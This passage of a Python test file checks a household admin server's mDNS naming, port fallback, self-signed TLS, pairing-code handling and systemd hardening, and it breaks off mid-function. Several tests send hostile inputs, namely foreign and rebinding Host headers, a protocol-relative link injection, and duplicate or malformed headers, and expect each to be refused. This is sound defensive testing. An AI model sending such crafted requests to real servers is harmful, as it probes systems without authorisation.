"""Tests for LAN discovery (mDNS), port selection/redirect, self-signed TLS, pre-pairing view, `check`, `code`, and Host header defense.

All network parts use fakes. One test starts the real ASGI server on 127.0.0.1 and sends a foreign Host header.
"""

from __future__ import annotations

import configparser
import datetime
import http.client
import importlib.util
import json
import os
import re
import socket
import stat
import subprocess
import time
from pathlib import Path
from typing import Any

import pytest
from admin_rig import PASSWORD, Home, Page
from cryptography import x509
from household_admin import check, files, mdns, ports, tls
from household_admin.__main__ import build_origins, main
from household_admin.auth import Auth
from household_admin.server import AdminApp
from onmysayso_infra.manifest import find_manifests, load_manifests
from onmysayso_infra.setup import SetupError, listens, steps_for_host
from onmysayso_infra.site import load_site

ROOT = Path(__file__).resolve().parents[3]


# ------------------------------------------------------------------ mDNS naming & backends

@pytest.mark.parametrize(("raw", "want"), [
    ("sayso", "sayso"),
    ("  SaySo.local. ", "sayso"),
    ("my-home", "my-home"),
    ("off", "off"),
    ("", "off"),
])
def test_mdns_name_normalization(raw: str, want: str) -> None:
    assert mdns.normalize_name(raw) == want


@pytest.mark.parametrize("bad", ["a.b", "has space", "-leading", "trailing-", "x" * 64, "bad_name"])
def test_invalid_mdns_names_are_refused(bad: str) -> None:
    with pytest.raises(ValueError):
        mdns.normalize_name(bad)


def test_default_names_and_conflict_fallback() -> None:
    assert mdns.candidate_names("sayso") == ["sayso", "onmysayso"]
    assert mdns.candidate_names("onmysayso") == ["onmysayso"]
    assert mdns.candidate_names("off") == []

    taken = {"sayso", "sayso-2", "onmysayso"}
    claims = mdns.resolve_claims("sayso", is_taken=lambda n: n in taken)
    assert [(c.requested, c.actual, c.taken, c.host) for c in claims] == [
        ("sayso", "sayso-3", True, "sayso-3.local"),
        ("onmysayso", "onmysayso-2", True, "onmysayso-2.local"),
    ]


def test_mdns_backend_selection_prefers_avahi_else_zeroconf_and_works_in_lxc_without_avahi() -> None:
    def _all_avahi(cmd: str) -> str | None:
        return f"/usr/bin/{cmd}"

    # Linux with avahi binaries AND running socket -> avahi.
    assert mdns.detect_backend(primary="sayso", platform="linux", which=_all_avahi, exists=lambda p: p == Path("/run/avahi-daemon/socket"), has_zeroconf=lambda: True) == "avahi"
    # LXC container on Linux: avahi binaries absent OR daemon socket absent -> zeroconf.
    assert mdns.detect_backend(primary="sayso", platform="linux", which=_all_avahi, exists=lambda _p: False, has_zeroconf=lambda: True) == "zeroconf"
    assert mdns.detect_backend(primary="sayso", platform="linux", which=lambda _c: None, exists=lambda _p: False, has_zeroconf=lambda: True) == "zeroconf"
    # macOS -> zeroconf.
    assert mdns.detect_backend(primary="sayso", platform="darwin", which=_all_avahi, exists=lambda _p: True, has_zeroconf=lambda: True) == "zeroconf"
    # Disabled -> off.
    assert mdns.detect_backend(primary="off", platform="linux", which=_all_avahi, exists=lambda _p: True, has_zeroconf=lambda: True) == "off"
    # Neither available -> none.
    assert mdns.detect_backend(primary="sayso", platform="linux", which=lambda _c: None, exists=lambda _p: False, has_zeroconf=lambda: False) == "none"


def test_avahi_advertise_detects_failed_publish_and_stops_by_own_pid() -> None:
    spawned: list[tuple[list[str], Any]] = []

    class FakeProc:
        def __init__(self, argv: list[str], rc: int | None = None) -> None:
            self.argv = argv
            self.rc = rc
            self.terminated = False

        def poll(self) -> int | None:
            if self.rc is not None:
                return self.rc
            return 0 if self.terminated else None

        def terminate(self) -> None:
            self.terminated = True

        def wait(self, timeout: float = 3) -> int:
            return 0

        def kill(self) -> None:
            self.terminated = True

    def fake_popen(argv: list[str], **_kw: Any) -> FakeProc:
        p = FakeProc(argv)
        spawned.append((argv, p))
        return p

    adv = mdns._avahi_advertise(
        [mdns.NameClaim("sayso", "sayso", False), mdns.NameClaim("onmysayso", "onmysayso", False)],
        port=443,
        tls=True,
        addresses=["192.0.2.10"],
        popen=fake_popen,
        check_delay=0.0,
    )
    assert adv.backend == "avahi" and adv.names == ["sayso.local", "onmysayso.local"] and adv.error == ""
    assert any("avahi-publish-address" in a[0] and "192.0.2.10" in a[0] for a in spawned)
    assert any("avahi-publish-service" in a[0] and "_https._tcp" in a[0] and "443" in a[0] for a in spawned)
    adv.stop()
    assert all(p.terminated for _, p in spawned)

    # Early exit of avahi-publish must be reported, not silently marked ok.
    fail_procs: list[FakeProc] = []

    def failing_popen(argv: list[str], **_kw: Any) -> FakeProc:
        p = FakeProc(argv, rc=1 if argv[0] == "avahi-publish-address" else None)
        fail_procs.append(p)
        return p

    bad = mdns._avahi_advertise(
        [mdns.NameClaim("sayso", "sayso", False)],
        port=443,
        tls=True,
        addresses=["192.0.2.10"],
        popen=failing_popen,
        check_delay=0.0,
    )
    assert bad.names == [] and "avahi-publish failed" in bad.error
    assert all(p.poll() is not None for p in fail_procs)
    assert any(p.terminated for p in fail_procs)


def test_zeroconf_detects_address_record_collision_and_retries_with_suffix() -> None:
    from zeroconf import NonUniqueNameException

    registered: list[dict[str, Any]] = []

    class FakeRecord:
        def __init__(self, address: str) -> None:
            self.address = address

    class FakeCache:
        def entries_with_name(self, name: str) -> list[FakeRecord]:
            if name == "sayso.local.":
                return [FakeRecord("192.0.2.99")]  # held by another host even with no matching service
            if name == "onmysayso.local.":
                return [FakeRecord("192.0.2.10")]  # our own address is not a collision
            return []

    class FakeInfo:
        def __init__(self, service_type: str, name: str, **kw: Any) -> None:
            self.service_type, self.name, self.kw = service_type, name, kw

    class FakeZC:
        closed = False
        cache = FakeCache()

        def register_service(self, info: FakeInfo, cooperating_responders: bool = False) -> None:
            if info.name.startswith("sayso-2."):
                raise NonUniqueNameException()
            registered.append({"type": info.service_type, "name": info.name, **info.kw})

        def unregister_service(self, info: FakeInfo) -> None:
            pass

        def close(self) -> None:
            self.closed = True

    zc = FakeZC()
    adv = mdns.ZeroconfAdvertiser(zc_factory=lambda: zc, info_factory=FakeInfo).advertise(
        [mdns.NameClaim("sayso", "sayso", False), mdns.NameClaim("onmysayso", "onmysayso", False)],
        port=443,
        tls=True,
        addresses=["192.0.2.10"],
    )
    assert adv.error == ""
    assert [(c.requested, c.actual, c.taken) for c in adv.claims] == [("sayso", "sayso-3", True), ("onmysayso", "onmysayso", False)]
    assert [r["name"] for r in registered] == ["sayso-3._https._tcp.local.", "onmysayso._https._tcp.local."]
    assert all(r["server"].endswith(".local.") and r["port"] == 443 for r in registered)
    adv.stop()
    assert zc.closed


# ------------------------------------------------------------------ ports & redirect

def test_port_selection_prefers_80_443_and_never_takes_port_in_use() -> None:
    assert ports.pick_port("0.0.0.0", tls=False, binder=lambda _h, _p: "ok").port == 80
    assert ports.pick_port("0.0.0.0", tls=True, binder=lambda _h, _p: "ok").port == 443

    # Without CAP_NET_BIND_SERVICE -> fallback 8790.
    c = ports.pick_port("0.0.0.0", tls=False, binder=lambda _h, p: "denied" if p == 80 else "ok")
    assert c.port == 8790 and c.tried == [(80, "denied"), (8790, "ok")]

    # Port 443 already in use -> never takes it, falls back to 8790.
    c2 = ports.pick_port("0.0.0.0", tls=True, binder=lambda _h, p: "in_use" if p == 443 else "ok")
    assert c2.port == 8790 and c2.tried == [(443, "in_use"), (8790, "ok")]

    # Both unavailable -> clear error.
    with pytest.raises(OSError, match="no free port"):
        ports.pick_port("0.0.0.0", tls=False, binder=lambda _h, _p: "in_use")


def test_plain_http_port_80_serves_guide_page_with_no_session_and_refuses_bad_hosts() -> None:
    allowed = frozenset({"sayso.local", "onmysayso.local", "192.0.2.10"})
    ok = ports.redirect_response(b"GET /rooms HTTP/1.1\r\nHost: sayso.local\r\n\r\n", allowed_hosts=allowed, target_scheme="https", target_port=443)
    assert ok.startswith(b"HTTP/1.1 200 OK\r\n")
    assert b"Set-Cookie:" not in ok and b"Location:" not in ok
    assert b"href=\"https://sayso.local/rooms\"" in ok
    assert b"Content-Security-Policy: default-src 'none'" in ok

    fallback = ports.redirect_response(b"GET / HTTP/1.1\r\nHost: 192.0.2.10\r\n\r\n", allowed_hosts=allowed, target_scheme="https", target_port=8790)
    assert b"href=\"https://192.0.2.10:8790/\"" in fallback

    evil = ports.redirect_response(b"GET / HTTP/1.1\r\nHost: attacker.example\r\n\r\n", allowed_hosts=allowed, target_scheme="https", target_port=443)
    assert evil.startswith(b"HTTP/1.1 421 Misdirected Request\r\n") and b"https://" not in evil

    # Protocol-relative path cannot inject an external link.
    proto_rel = ports.redirect_response(b"GET //evil.example HTTP/1.1\r\nHost: sayso.local\r\n\r\n", allowed_hosts=allowed, target_scheme="https", target_port=8790)
    assert b"href=\"https://sayso.local:8790/\"" in proto_rel and b"evil.example" not in proto_rel

    # Malformed IPv6 Host, bare LF, and duplicate Host return 400 (never crash or smuggle headers).
    for bad in (
        b"GET / HTTP/1.1\r\nHost: [\r\n\r\n",
        b"GET / HTTP/1.1\nHost: sayso.local\r\n\r\n",
        b"GET / HTTP/1.1\r\nHost: sayso.local\r\nHost: sayso.local\r\n\r\n",
    ):
        assert ports.redirect_response(bad, allowed_hosts=allowed, target_scheme="https", target_port=443).startswith(b"HTTP/1.1 400 Bad Request\r\n")


# ------------------------------------------------------------------ self-signed TLS

def test_self_signed_cert_stability_expiry_and_bad_key_handling(tmp_path: Path) -> None:
    now = datetime.datetime(2026, 12, 30, 12, 0, tzinfo=datetime.timezone.utc)
    first = tls.ensure_self_signed(tmp_path, names=["sayso.local", "onmysayso.local"], addresses=["192.0.2.10"], now=now)
    assert first.created and stat.S_IMODE(first.key_path.stat().st_mode) == 0o600
    assert first.fingerprint == tls.cert_fingerprint(first.cert_path)
    cert = x509.load_pem_x509_certificate(first.cert_path.read_bytes())
    san = cert.extensions.get_extension_for_class(x509.SubjectAlternativeName).value
    assert {"sayso.local", "onmysayso.local", "localhost"} <= set(san.get_values_for_type(x509.DNSName))
    assert "192.0.2.10" in {str(ip) for ip in san.get_values_for_type(x509.IPAddress)}

    # Same names -> reused (fingerprint unchanged).
    again = tls.ensure_self_signed(tmp_path, names=["sayso.local", "onmysayso.local"], addresses=["192.0.2.10"], now=now)
    assert not again.created and again.fingerprint == first.fingerprint

    # Ephemeral DHCP / docker / temporary IPv6 changes do NOT churn the certificate.
    ephemeral = tls.ensure_self_signed(tmp_path, names=["sayso.local", "onmysayso.local"], addresses=["192.0.2.10", "172.17.0.1", "2001:db8::abcd"], now=now)
    assert not ephemeral.created and ephemeral.fingerprint == first.fingerprint

    # Name changed (e.g. sayso-2.local after collision) -> regenerated with new name.
    changed = tls.ensure_self_signed(tmp_path, names=["sayso-2.local", "onmysayso.local"], addresses=["192.0.2.10"], now=now)
    assert changed.created and changed.fingerprint != first.fingerprint

    # Near/past expiry -> regenerated.
    soon_expired = tls.ensure_self_signed(tmp_path, names=["sayso-2.local", "onmysayso.local"], addresses=["192.0.2.10"], now=now + datetime.timedelta(days=tls.VALID_DAYS - 3))
    assert soon_expired.created and soon_expired.fingerprint != changed.fingerprint

    # Loose key permissions (0644) -> regenerated with 0600.
    os.chmod(soon_expired.key_path, 0o644)
    tightened = tls.ensure_self_signed(tmp_path, names=["sayso-2.local", "onmysayso.local"], addresses=["192.0.2.10"], now=now + datetime.timedelta(days=tls.VALID_DAYS - 3))
    assert tightened.created and stat.S_IMODE(tightened.key_path.stat().st_mode) == 0o600

    # Garbage key file -> regenerated cleanly.
    tightened.key_path.write_text("not a pem key")
    os.chmod(tightened.key_path, 0o600)
    repaired = tls.ensure_self_signed(tmp_path, names=["sayso-2.local", "onmysayso.local"], addresses=["192.0.2.10"], now=now + datetime.timedelta(days=tls.VALID_DAYS - 3))
    assert repaired.created and repaired.fingerprint != tightened.fingerprint

    # Mismatched key from another cert -> regenerated.
    other_dir = tmp_path / "other"
    other = tls.ensure_self_signed(other_dir, names=["sayso-2.local", "onmysayso.local"], now=now + datetime.timedelta(days=tls.VALID_DAYS - 3))
    repaired.key_path.write_bytes(other.key_path.read_bytes())
    os.chmod(repaired.key_path, 0o600)
    rematched = tls.ensure_self_signed(tmp_path, names=["sayso-2.local", "onmysayso.local"], now=now + datetime.timedelta(days=tls.VALID_DAYS - 3))
    assert rematched.created and rematched.fingerprint != repaired.fingerprint


# ------------------------------------------------------------------ origins & Host header (DNS rebinding)

def test_build_origins_includes_only_advertised_names_host_addresses_and_explicit_allow_origin() -> None:
    origins = build_origins(
        scheme="http",
        port=80,
        host="0.0.0.0",
        advertised_names=["sayso.local", "onmysayso.local"],
        addresses=["127.0.0.1", "192.0.2.10", "2001:db8::5"],
        extra=["https://proxy.example"],
    )
    assert origins == frozenset({
        "http://sayso.local",
        "http://onmysayso.local",
        "http://localhost",
        "http://127.0.0.1",
        "http://192.0.2.10",
        "http://[2001:db8::5]",
        "https://proxy.example",
    })


def test_foreign_host_header_refused_in_process(home: Home) -> None:
    home.app = AdminApp(home.engine, frozenset({"http://sayso.local", "http://onmysayso.local", "http://192.0.2.10"}))
    page = Page(home)
    assert page.get("/api/v1/session", headers={"host": "sayso.local"})["set_up"] is False
    assert page.last_status == 200
    assert page.get("/api/v1/session", headers={"host": "SaySo.local"})["set_up"] is False
    assert page.last_status == 200
    for evil in ("evil.example", "sayso.local.evil.example", "192.0.2.99", ""):
        err = page.get("/api/v1/session", headers={"host": evil})["error"]
        assert page.last_status == 421 and err["code"] == "wrong_host", evil


def test_foreign_host_header_refused_by_real_server_on_loopback(served: tuple[Home, str]) -> None:
    """Starts the server on 127.0.0.1 and verifies a foreign Host header is refused with 421 (DNS rebinding defence)."""
    _, address = served
    host_port = address.removeprefix("http://")
    conn = http.client.HTTPConnection(host_port, timeout=5)
    try:
        conn.request("GET", "/api/v1/session", headers={"Host": "rebind.evil.example"})
        got = conn.getresponse()
        body = json.loads(got.read())
        assert got.status == 421 and body["error"]["code"] == "wrong_host"
    finally:
        conn.close()


# ------------------------------------------------------------------ pre-pairing lock & one-time code file

def test_pre_pairing_session_returns_command_not_code_and_door_shows_only_prompt(home: Home) -> None:
    cmd = "sudo -u onmysayso-admin /opt/onmysayso-admin-venv/bin/household-admin code --folder /etc/onmysayso"
    home.app = AdminApp(home.engine, frozenset({"http://127.0.0.1:8790"}), code_command=cmd)
    page = Page(home)
    state = page.get("/api/v1/session")
    assert state["set_up"] is False and state["code_command"] == cmd and state["tls"] is False
    assert home.auth.setup_code not in json.dumps(state)

    # Code file on disk is 0600 and deleted once password is set.
    code_file = home.folder / "admin" / "setup-code"
    assert code_file.read_text().strip() == home.auth.setup_code
    assert stat.S_IMODE(code_file.stat().st_mode) == 0o600

    # `session` must never expose a server-supplied fingerprint (circular check).
    assert "tls_fingerprint" not in state
    # `door.js` shows the exact required sentence, warns others can act as the owner, and never renders a server fingerprint.
    door_js = (ROOT / "apps/household-admin/src/household_admin/static/screens/door.js").read_text()
    assert "Open the one-time code on the computer it runs on" in door_js
    assert "act as the owner" in door_js
    assert "tls_fingerprint" not in door_js

    page.post("/api/v1/session/set-up", {"code": home.auth.setup_code, "password": PASSWORD})
    assert page.last_status == 200 and page.last["set_up"] is True and page.last["code_command"] == ""
    assert not code_file.exists()


def test_code_subcommand_prints_live_endpoint_fingerprint_and_supports_new(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    admin_dir = tmp_path / "admin"
    auth = Auth(admin_dir)
    made = tls.ensure_self_signed(admin_dir, names=["sayso-2.local"], addresses=["192.0.2.10"])
    (admin_dir / "endpoint.json").write_text(json.dumps({"scheme": "https", "host": "0.0.0.0", "port": 8443, "names": ["sayso-2.local"], "tls_self_signed": True}))
    # Even without host/port/tls flags, endpoint.json gives the real URL and fingerprint.
    rc = main(["code", "--folder", str(tmp_path)])
    out = capsys.readouterr().out
    assert rc == 0 and auth.setup_code in out and made.fingerprint in out and "https://sayso-2.local:8443/#code=" in out and "warning" in out.lower()

    # --new rotates the code explicitly.
    rc_new = main(["code", "--folder", str(tmp_path), "--new"])
    out_new = capsys.readouterr().out
    new_code = Auth.read_setup_code(admin_dir)
    assert rc_new == 0 and new_code != auth.setup_code and new_code in out_new

    auth.set_up(new_code, PASSWORD, "127.0.0.1")
    # After pairing, code returns 1 but still prints address and fingerprint so the owner can re-check.
    rc_after = main(["code", "--folder", str(tmp_path)])
    captured = capsys.readouterr()
    assert rc_after == 1 and made.fingerprint in captured.out and re.search(r"(^|\s)https://sayso-2\.local:8443/(\s|$)", captured.out)


def test_main_wires_self_signed_tls_never_prints_code_and_excludes_unclaimed_names(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    from household_admin import demo

    folder = demo.make_folder(tmp_path)
    seen: list[tuple[Any, Any]] = []

    class FakeServer:
        def __init__(self, config: Any, app: Any) -> None:
            seen.append((config, app))

        def run(self) -> None:
            pass

    class FakeRedirect:
        error = ""

        def __init__(self, *a: Any, **kw: Any) -> None:
            pass

        def start(self) -> bool:
            return False

    monkeypatch.setattr("household_admin.__main__._Server", FakeServer)
    monkeypatch.setattr("household_admin.__main__.signal.signal", lambda *a: None)
    monkeypatch.setattr("household_admin.ports.RedirectServer", FakeRedirect)
    monkeypatch.setattr("household_admin.mdns.local_addresses", lambda: ["127.0.0.1", "192.0.2.10"])
    # Return an Advertisement where sayso.local could NOT be claimed.
    monkeypatch.setattr(
        "household_admin.mdns.start_advertising",
        lambda *a, **kw: mdns.Advertisement("zeroconf", [mdns.NameClaim("sayso", "sayso", True, ok=False, error="all taken")]),
    )
    rc = main(["--folder", str(folder), "--host", "0.0.0.0", "--port", "8443", "--self-signed", "--allow-origin", "https://proxy.example"])
    out = capsys.readouterr().out
    assert rc == 0 and len(seen) == 1
    cfg, app = seen[0]
    assert cfg.ssl_certfile is not None and Path(cfg.ssl_certfile).is_file()
    assert cfg.ssl_keyfile is not None and Path(cfg.ssl_keyfile).is_file()
    assert app.origins == frozenset({
        "https://proxy.example",
        "https://localhost:8443",
        "https://127.0.0.1:8443",
        "https://192.0.2.10:8443",
    })
    code = Auth.read_setup_code(folder / "admin")
    assert code and code not in out


# ------------------------------------------------------------------ household-admin check

def test_check_reports_taken_name_fallback_port_tls_and_firewall(tmp_path: Path) -> None:
    def fake_fw(argv: list[str], **_kw: Any) -> subprocess.CompletedProcess[str]:
        if argv == ["ufw", "status"]:
            return subprocess.CompletedProcess(argv, 0, stdout="Status: active\nTo Action\n22/tcp ALLOW\n", stderr="")
        return subprocess.CompletedProcess(argv, 1, stdout="", stderr="")

    report = check.run_check(
        host="0.0.0.0",
        port=8790,
        auto_port=True,
        primary_name="sayso",
        use_tls=False,
        self_signed=False,
        tls_cert=None,
        addresses=["127.0.0.1", "192.0.2.10"],
        binder=lambda _h, p: "denied" if p == 80 else "ok",
        mdns_backend="zeroconf",
        is_taken=lambda n: n == "sayso",
        fw_which=lambda cmd: "/usr/sbin/ufw" if cmd == "ufw" else None,
        fw_run=fake_fw,
    )
    assert report.port == 8790 and report.port_tried == [(80, "denied"), (8790, "ok")]
    assert report.claims[0].host == "sayso-2.local" and report.claims[0].taken is True
    assert {"http://sayso-2.local:8790/", "http://192.0.2.10:8790/"} <= set(report.urls)
    assert report.firewall.state == "blocked" and "tcp/8790" in report.firewall.summary and "udp/5353" in report.firewall.summary
    text = check.format_report(report)
    assert "TAKEN -> using sayso-2.local" in text and "act as the owner" in text


def test_check_cli_json_handles_off_and_unknown_firewall(capsys: pytest.CaptureFixture[str]) -> None:
    assert main(["check", "--host", "127.0.0.1", "--port", "8790", "--name", "off", "--json"]) == 0
    data = json.loads(capsys.readouterr().out)
    assert data["mdns_backend"] == "off" and data["urls"] == ["http://127.0.0.1:8790/", "http://localhost:8790/"]


# ------------------------------------------------------------------ deploy manifest, parsed units, polkit, root helper

def _parse_unit(text: str) -> configparser.ConfigParser:
    cp = configparser.ConfigParser(interpolation=None)
    cp.optionxform = str  # type: ignore[method-assign]
    cp.read_string(text)
    return cp


def _admin_steps(tmp_path: Path, extra_cfg: str = "") -> tuple[dict[str, Any], list[str]]:
    tmp_path.mkdir(parents=True, exist_ok=True)
    manifests = load_manifests(find_manifests(ROOT))
    sha = "b" * 40
    site_file = tmp_path / "site.toml"
    site_file.write_text(
        'schema = 1\nsite = "t"\n[hosts.h]\ntransport = "local"\n'
        f'[components.core]\nhost = "h"\n[components.core.config]\ncommit = "{sha}"\nllm_url = "http://192.0.2.20:8080"\nllm_model = "m"\n'
        f'[components.household-admin]\nhost = "h"\n[components.household-admin.config]\ncommit = "{sha}"\n{extra_cfg}'
    )
    site = load_site(site_file)
    steps = {s.id: s for s in steps_for_host(site, manifests, "h", ["household-admin"])}
    return steps, listens(site, manifests, "h")


def test_household_admin_manifest_is_loopback_default_isolated_and_hardened(tmp_path: Path) -> None:
    steps, summary_lines = _admin_steps(tmp_path)
    assert list(steps) == [
        "household-admin/user",
        "household-admin/prebuild-source",
        "household-admin/prebuild",
        "household-admin/source",
        "household-admin/venv",
        "household-admin/apply-helper",
        "household-admin/data-dir",
        "household-admin/unit",
    ]
    data_step = steps["household-admin/data-dir"]
    assert data_step.params["argv"] == [
        ["install", "-d", "-m", "700", "-o", "onmysayso-admin", "-g", "onmysayso-admin", "/var/lib/onmysayso-admin"],
        ["/usr/local/bin/onmysayso-admin-apply", "--refresh-page", "--source", "/var/lib/onmysayso-admin", "--dest", "/etc/onmysayso", "--page-user", "onmysayso-admin"],
    ]
    assert data_step.params["check"] == ["test", "-s", "/var/lib/onmysayso-admin/household.json"]
    assert "sh" not in [a[0] for a in data_step.params["argv"]]
    # Check returns non-zero on an empty folder (fresh install) and zero when household.json exists (leaves draft alone).
    fresh_dir, draft_dir = tmp_path / "fresh-data", tmp_path / "draft-data"
    fresh_dir.mkdir()
    draft_dir.mkdir()
    (draft_dir / "household.json").write_text('{"devices": []}\n')
    assert subprocess.run(["test", "-s", str(fresh_dir / "household.json")]).returncode != 0
    assert subprocess.run(["test", "-s", str(draft_dir / "household.json")]).returncode == 0
    manifest_text = (ROOT / "deploy/household-admin/component.toml").read_text()
    assert "chown_tree" not in manifest_text
    assert all("chown" not in str(s.params) for sid, s in steps.items() if sid != "household-admin/apply-helper")
    assert "polkit" not in manifest_text and "onmysayso-admin-apply.service" not in manifest_text
    assert not (ROOT / "deploy/household-admin/polkit-onmysayso-admin.rules.tmpl").exists()
    assert not (ROOT / "deploy/household-admin/onmysayso-admin-apply.service.tmpl").exists()

    unit = _parse_unit(str(steps["household-admin/unit"].params["content"]))
    svc = unit["Service"]
    assert svc["User"] == "onmysayso-admin"
    assert svc["Group"] == "onmysayso-admin"
    assert svc["StateDirectory"] == "onmysayso-admin"
    assert svc["StateDirectoryMode"] == "0700"
    assert svc["CapabilityBoundingSet"] == "CAP_NET_BIND_SERVICE"
    assert svc["AmbientCapabilities"] == "CAP_NET_BIND_SERVICE"
    assert svc["NoNewPrivileges"] == "yes"
    assert svc["ProtectSystem"] == "strict"
    assert svc["ProtectHome"] == "yes"
    assert svc["PrivateTmp"] == "yes"
    assert svc["PrivateDevices"] == "yes"
    assert svc["RestrictSUIDSGID"] == "yes"
    assert svc["LockPersonality"] == "yes"
    assert svc["RestrictRealtime"] == "yes"
    assert svc["UMask"] == "0077"
    assert svc["ReadWritePaths"] == "/var/lib/onmysayso-admin"
    assert svc["MemoryMax"] == "512M" and svc["TasksMax"] == "128"
    assert "AF_INET" in svc["RestrictAddressFamilies"]
    assert svc["SystemCallFilter"] == "@system-service"
    assert "--host 127.0.0.1" in svc["ExecStart"]
    assert "--folder /var/lib/onmysayso-admin" in svc["ExecStart"]
    assert "--allow-origin none" in svc["ExecStart"] and "--proxy none" in svc["ExecStart"]
    assert "--host 127.0.0.1 --port 8790 --name sayso --tls-mode off" in svc["ExecStart"]

    helper_step = steps["household-admin/apply-helper"]
    assert helper_step.params["path"] == "/usr/local/bin/onmysayso-admin-apply"
    assert helper_step.params["mode"] == "0755"
    assert steps["household-admin/venv"].params["undo"] == ["rm", "-rf", "--", "/opt/onmysayso-admin-venv"]
    assert steps["household-admin/user"].params["undo"] == ["userdel", "onmysayso-admin"]

    # Plain HTTP warning in settings.js must remain present; Apply button from page must be gone.
    settings_js = (ROOT / "apps/household-admin/src/household_admin/static/screens/settings.js").read_text()
    assert "Plain HTTP. Anyone on your home network who watches traffic can read your password" in settings_js
    assert "settings.apply" not in settings_js

    # Top-of-every-screen draft banner in app.js must carry the exact text, and nothing that copies the command.
    app_js = (ROOT / "apps/household-admin/src/household_admin/static/app.js").read_text()
    assert "Saved here, not in use yet." in app_js and "To use it, run this on the machine: " in app_js
    assert "sudo onmysayso-admin-apply" in app_js and "Copy" not in app_js and "Copy command" not in settings_js

    summary = "\n".join(summary_lines)
    assert "loopback only" in summary and "root-owned" in summary and "StateDirectory" in summary
    assert "sudo onmysayso-admin-apply" in summary and "polkit" not in summary

    with pytest.raises(SetupError, match="self-signed"):
        _admin_steps(tmp_path / "lan_no_tls", 'bind = "0.0.0.0"\ntls = "off"\n')
    lan_steps, lan_summary = _admin_steps(tmp_path / "lan_tls", 'bind = "0.0.0.0"\ntls = "self-signed"\nallow_origin = "https://proxy.example"\nproxy = "127.0.0.1"\n')
    lan_exec = _parse_unit(str(lan_steps["household-admin/unit"].params["content"]))["Service"]["ExecStart"]
    assert "--host 0.0.0.0" in lan_exec and "--tls-mode self-signed" in lan_exec and "--allow-origin https://proxy.example" in lan_exec and "--proxy 127.0.0.1" in lan_exec
    assert "self-signed TLS" in "\n".join(lan_summary) and "HTTPS guide page" in "\n".join(lan_summary)


def _load_apply_helper() -> Any:
    path = ROOT / "deploy/household-admin/onmysayso-admin-apply.py"
    spec = importlib.util.spec_from_file_location("onmysayso_admin_apply", path)
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def _valid_household(tmp_path: Path, **overrides: Any) -> dict[str, Any]:
    doc: dict[str, Any] = {
        "version": 1,
        "state_dir": str(tmp_path / "state"),
        "turn_deadline_s": 20,
        "devices": [],
        "llm": {"url": "http://127.0.0.1:8080/v1", "model": "m", "api_key_env": "LLM_API_KEY"},
        "ha": {"url": "http://127.0.0.1:8123", "dry_run": True},
        "policy": {"dir": "policies", "decisions": {}},
    }
    doc.update(overrides)
    return doc


def _helper_args(src: Path, dst: Path, *extra: str) -> list[str]:
    import sys
    return ["--source", str(src), "--dest", str(dst), "--core-python", sys.executable, "--core-dir", str(ROOT / "core-py"), *extra]


def _fake_tty(monkeypatch: pytest.MonkeyPatch, answers: list[str], *, root: bool = True) -> None:
    import pwd
    import types
    monkeypatch.setattr(os, "geteuid", lambda: 0 if root else 1000)
    monkeypatch.setattr("sys.stdin.isatty", lambda: True)
    monkeypatch.setattr("sys.stdout.isatty", lambda: True)
    if root:
        monkeypatch.setattr(pwd, "getpwnam", lambda _u: types.SimpleNamespace(pw_uid=65534, pw_gid=65534))
        monkeypatch.setattr(os, "chown", lambda _p, _u, _g: None)
    it = iter(answers)
    monkeypatch.setattr("builtins.input", lambda _prompt="": next(it))


def _seed_src_dst(tmp_path: Path, doc: dict[str, Any] | None = None, secrets_text: str = "LLM_API_KEY=made-up-key\n") -> tuple[Path, Path]:
    src, dst = tmp_path / "src", tmp_path / "dst"
    for d in (src / "policies", src / "satellites", src / "admin", dst / "policies", dst / "satellites"):
        d.mkdir(parents=True, exist_ok=True)
    base = doc or _valid_household(tmp_path)
    (src / "household.json").write_text(json.dumps(base))
    if secrets_text:
        (src / "secrets.env").write_text(secrets_text)
    dst_doc = json.loads(json.dumps(base))
    dst_doc["policy"]["dir"] = str(dst / "policies")
    (dst / "household.json").write_text(json.dumps(dst_doc, indent=2) + "\n")
    os.chmod(dst / "household.json", 0o600)
    if secrets_text:
        (dst / "secrets.env").write_text(secrets_text)
        os.chmod(dst / "secrets.env", 0o600)
    return src, dst


def test_apply_helper_requires_root_and_real_terminal(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]) -> None:
    mod = _load_apply_helper()
    src, dst = _seed_src_dst(tmp_path)
    # Non-root refused even on a TTY.
    _fake_tty(monkeypatch, ["yes"], root=False)
    assert mod.main(_helper_args(src, dst)) == 1
    assert "must run as root" in capsys.readouterr().err
    # Non-TTY stdin refused even as root.
    monkeypatch.setattr(os, "geteuid", lambda: 0)
    monkeypatch.setattr("sys.stdin.isatty", lambda: False)
    monkeypatch.setattr("sys.stdout.isatty", lambda: True)
    assert mod.main(_helper_args(src, dst)) == 1
    assert "real terminal" in capsys.readouterr().err
    # Non-TTY stdout refused even as root.
    monkeypatch.setattr("sys.stdin.isatty", lambda: True)
    monkeypatch.setattr("sys.stdout.isatty", lambda: False)
    assert mod.main(_helper_args(src, dst)) == 1
    assert "real terminal" in capsys.readouterr().err


def test_apply_helper_diff_ascii_env_truncation_secrets_conflicts_and_prompt(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    mod = _load_apply_helper()
    assert mod.FORBIDDEN_ENV_EXACT == files.FORBIDDEN_ENV_EXACT
    assert mod.FORBIDDEN_ENV_PREFIXES == files.FORBIDDEN_ENV_PREFIXES

    src, dst = _seed_src_dst(tmp_path, secrets_text="LLM_API_KEY=old-secret-value\nHA_TOKEN=keep-ha-token\n")
    _REAL_RUN = subprocess.run
    def _stub_run(argv: Any, **kw: Any) -> Any:
        if argv[0] == "systemctl":
            return subprocess.CompletedProcess(argv, 0, "", "")
        return _REAL_RUN(argv, **{k: v for k, v in kw.items() if k not in ("user", "group", "extra_groups")})
    monkeypatch.setattr(subprocess, "run", _stub_run)

    # First sync via --refresh-page (simulated non-root subprocess).
    orig_getuid = os.geteuid
    monkeypatch.setattr(mod, "_refresh_page", lambda s, u, hh, pol, sat, st, *, consume_deleted: mod._write_page({
        "source": s, "household": json.dumps(mod._policy_dir(hh, None)[0], indent=2) + "\n",
